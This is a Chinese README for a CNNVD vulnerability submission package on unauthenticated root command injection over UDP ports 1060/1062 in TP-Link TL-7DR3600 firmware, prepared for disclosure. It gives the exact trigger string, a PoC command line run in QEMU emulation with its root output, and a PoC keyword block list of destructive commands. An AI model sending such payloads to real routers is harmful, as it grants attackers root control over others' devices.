# CNNVD 漏洞报送材料 — TP-Link TL-7DR3600（F-08）

- 漏洞名称：TP-Link TL-7DR3600 路由器 ATE UDP 服务未鉴权命令执行漏洞
- 内部编号：F-08
- 目标型号：TP-Link TL-7DR3600 V2.0
- 目标固件：TL-7DR3600 V2.0 升级软件 1.0.6（Build 20260701 Rel.37532）
- 漏洞类型：OS 命令注入（CWE-78）、缺失鉴权（CWE-306）
- 综合定级：高危（P1）
- 整理日期：2026-12-16

## 一、与 CNNVD 报送材料的对应

| CNNVD 常见报送要求 | 本包对应位置 | 状态 |
| --- | --- | --- |
| 漏洞报告（Word） | `01_漏洞报告/TL-7DR3600_F08_安全漏洞报告.docx` | 已放入（报送人修订版，勿覆盖） |
| PoC / EXP | `03_PoC与EXP/poc_F08.py`、`03_PoC与EXP/README_PoC.md` | 已放入 |
| 待测试程序（受影响固件） | `02_待测试程序_固件/TL-7DR3600 V2.0_1.0.6_Build_20260701_Rel.37532.bin` | 已放入 |
| 漏洞证明 / 分析证据 | `04_复现与验证证据/`（验证结论 JSON、静态解编译片段、分析报告、证据摘要） | 已放入 |
| 复现脚本 / 环境说明 | `05_复现环境与脚本/` | 已放入 |
| 复现操作录屏 | `06_复现录屏/` | **待补**：当前工作区没有现成录屏文件，按 `F08_录屏步骤.md` 录制后放入 |

> 说明：上方“常见报送要求”依据公开的 CNVD/CNNVD 个人申报经验整理（Word 报告 + POC/EXP + 待测试程序 + 复现操作录屏）；实际字段以 CNNVD 报送平台为准。漏洞简述、影响版本、修复建议等可在 `CNNVD漏洞报送信息.md` 中直接取用。

## 二、目录结构

```
CNNVD_TL-7DR3600_F08_漏洞报送材料/
├─ README_提交说明.md                本文件
├─ CNNVD漏洞报送信息.md              可直接用于平台填报的漏洞信息汇总
├─ 文件清单与校验值.txt              全部文件的 SHA256 / 大小（含固件 MD5）
├─ 01_漏洞报告/
│  └─ TL-7DR3600_F08_安全漏洞报告.docx
├─ 02_待测试程序_固件/
│  ├─ TL-7DR3600 V2.0_1.0.6_Build_20260701_Rel.37532.bin
│  └─ dms_原版提取_md5_c7b9c5baa31ea870455dc67383efff7f
├─ 03_PoC与EXP/
│  ├─ poc_F08.py
│  └─ README_PoC.md
├─ 04_复现与验证证据/
│  ├─ 证据摘要.md
│  ├─ verify_F08.json
│  ├─ mining_F08.json
│  ├─ phase1_static_dynamic.md
│  └─ static_decompile/
│     ├─ ate.c / ateinit.c / ateport.c / d13.c
├─ 05_复现环境与脚本/
│  ├─ README_脚本说明.md
│  └─ demo_F08.sh / restart_clean.sh / restart_ate.sh / control_f08c.sh
│     / verify_ate3.sh / p_ate3.py / timing_ate.py / chk_patch_state.sh
│     / chk_exec_env.sh / test_pristine_demo.sh
└─ 06_复现录屏/
   ├─ F08_录屏步骤.md
   └─ README_录屏待补.md
```

> 报告及证据 JSON 中沿用了分析目录的相对路径（`report/verify_F08.json`、`report/mining_F08.json`、`probe/poc_F08.py`、`probe/demo_F08.sh`、`artifacts/idx/*.c` 等），对应本包中的 `04_复现与验证证据/`、`03_PoC与EXP/`、`05_复现环境与脚本/`、`04_复现与验证证据/static_decompile/`。

## 三、关键校验值

| 文件 | 校验值 |
| --- | --- |
| 固件 `.bin`（39,715,328 字节） | MD5 `fff9c786ea73fa73218e6b5d98005242`；SHA256 `A13700050B5F646FBC7FFDDE12009D8E1C3266DEE5D60E52AF137DD480A7C1B3` |
| 固件内 `/bin/dms`（7,177,128 字节，原版） | MD5 `c7b9c5baa31ea870455dc67383efff7f` |
| `TL-7DR3600_F08_安全漏洞报告.docx` | SHA256 `08EC5A8F26380E101E2B7ABC2C44330518B703C3FC09DC9A2258142E86E2E33D` |

完整清单与所有文件的 SHA256 见 `文件清单与校验值.txt`。

## 四、复现方法（QEMU 用户态仿真，已验证）

环境：Kali Linux + `qemu-arm-static` 用户态 + chroot，rootfs 位于 `/home/kali/fw/rootfs`。

```bash
# 1) 启动并确认监听（dms 以 root 运行，绑定 0.0.0.0:1060/1062）
bash /home/kali/fw/restart_clean.sh
ss -lun | grep -E ':1060|:1062'

# 2) 等待约 25 秒（仿真环境下 ATE 工作线程启动约需 20 秒）

# 3) 正向复现：单个 UDP 报文触发 root 命令执行
python3 /home/kali/fw/poc_F08.py --target 127.0.0.1:1060 \
  --payload 'echo read; /bin/busybox id > /tmp/f08_uid_1060' \
  --marker-file /home/kali/fw/rootfs/tmp/f08_uid_1060 --wait 30
cat /home/kali/fw/rootfs/tmp/f08_uid_1060

# 4) 1062 端口同样 PASS；1061（未监听）FAIL
```

输出关键点：`VERDICT: PASS (command_exec: marker ... created on target side)`，标记文件内容为 `uid=0(root) gid=0(root) groups=0(root)`。

一键演示（录屏用）：`bash /home/kali/fw/demo_F08.sh`。

## 五、已完成验证摘要

- 端口：`apps_ateInit@0x004adb98` 将 UDP 1060/1062 绑定在 `0.0.0.0`；`MmtAteParse@0x004ada20` 按换行拆行；`FUN_004ad2fc@0x004ad2fc` 仅在包含 `"echo "` 与 `"read"` 时 `systemExec(param_1)`，无任何鉴权或来源校验。
- 复现稳定性：3 轮全新启动 × {127.0.0.1, 192.168.1.1} × {1060, 1062} = **12/12** 生成标记。
- 负向对照：未监听端口 1061 无效果；将 `FUN_004ad2fc` 入口改为 `bx lr`（文件偏移 `0x49d2fc`）后 1060/1062 均无标记，恢复后复测通过。
- 状态：写入管理员密码使 `activate_status=2` 后仍可触发。
- 无补丁复现：原版 `/bin/dms`（MD5 `c7b9c5baa31ea870455dc67383efff7f`）在最后一次复核中 1060/1062 PASS、1061 FAIL。

## 六、注意事项

1. 所有验证均在 QEMU 用户态仿真环境完成，未在真实硬件上复测；真实 LAN/WAN 可达性与设备激活状态建议提交前补充复核。
2. `poc_F08.py` 默认 `--safe`，会拒绝包含 `rm/reboot/flash/nvram` 等破坏性关键字的载荷；仅在授权测试环境使用。
3. 脚本中的路径、`sudo` 口令（`kali`）均为实验虚拟机环境设置，换环境复现时按实际调整。
4. 录屏文件请按 `06_复现录屏/F08_录屏步骤.md` 录制（建议 `.mp4`，或 VM 内 `recordmydesktop` 输出的 `.ogv`）并放入 `06_复现录屏/`。
5. 报送前请在 `CNNVD漏洞报送信息.md` 中补全报送人/单位/联系方式等 `[待填写]` 项。
